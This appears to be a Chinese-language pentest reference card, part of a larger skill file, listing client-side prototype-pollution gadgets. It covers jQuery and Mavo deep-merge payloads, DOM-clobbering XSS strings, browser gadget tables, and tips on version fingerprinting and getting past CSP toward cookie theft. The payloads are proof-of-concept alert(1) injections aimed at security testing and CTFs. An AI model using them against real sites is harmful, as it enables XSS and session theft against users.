# 客户端原型链污染 gadget 表

本文件是 [prototype-pollution SKILL.md](../SKILL.md) 的浏览器侧 gadget 速查。服务端 RCE 见 [server-rce.md](server-rce.md)。

## 1. jQuery `$.extend(true, ...)` <3.4.0

最经典客户端可污染 sink。深合并时沿 `__proto__` 上写。

```js
$.extend(true, {}, JSON.parse('{"__proto__":{"polluted":"yes"}}'))
// Object.prototype.polluted === "yes"
```

### XSS gadget（jQuery HTML 注入默认）
污染影响 `$.htmlPrefilter`/默认 tag 行为已多半修复，但老站点配 DOM clobbering 仍可中。

### 触发模板
```json
{"__proto__":{"constructor":{"prototype":{"onload":"alert(1)"}}}}
```
配合页面里 `$.extend(true, {}, userInput)` → 后续 `$('<div>').html(...)` 渲染。

## 2. Mavo framework

Mavo 老版本 `$.extend`-style 深合并 + eval 路径：
```json
{"__proto__":{"mv-attribute":"x' onload=alert(1) '"}}
```

## 3. DOM clobbering 配合

污染 `Object.prototype` 的 HTML 属性默认值，让后续未显式赋值的对象带上 clobber 属性：
```json
{"__proto__":{"html":"<img src=x onerror=alert(1)>"}}
```
见渲染路径取 `obj.html` 时若未赋值则取 polluted 值。

## 4. 浏览器自带 gadget（多数已修，按版本查）

| gadget（CVE/研究） | 污染属性 | 触发 | 状态 |
|---|---|---|---|
| `Object.prototype.kind` → PaymentRequest | kind | Payment API | 已修 |
| `Object.prototype.url` → fetch default | url | 全局 fetch | 看版本 |
| `Object.prototype.then` → Promise | then | 异步链 | 已修 |
| `Object.prototype.method` → XMLHttpRequest | method | XHR | 看版本 |
| `Object.prototype.headers` → fetch/XHR | headers | 请求头 | 看版本 |

老 Chromium / 老 Safari gadget 仍可中，CTF 经常用。

## 5. 检测/防御方向（用于反向理解 gadget）

- **PPScan**：被动扫 JS 找 merge sink + 污染点
- **DOMPurify** 配合 `<iframe>`：拦截 HTML gadget
- 框架升级：jQuery≥3.4.0 / Lodash≥4.17.20 / `Object.create(null)` 隔离

## 6. 实战注意

- **客户端 sink 多半只能 XSS**——浏览器没有 `child_process`，上限是 Cookie 偷/CSRF/钓鱼。
- **先指纹 jQuery/Lodash 版本**——老版本才中，新版本直接放弃这一路。
- **DOM clobbering 与原型链常配合**——单独 clobber 不够，污染补默认值才闭环。
- **CSP 挡 inline script**——XSS gadget 走 inline 会被 CSP 拦，改走 `<img src=x onerror>` 或外链。

## 7. 本地 PAT 语料指针

`../payloads-all-the-things/references/Prototype Pollution/README.md` 含更多 client gadget 与 CVE 表，按需读。
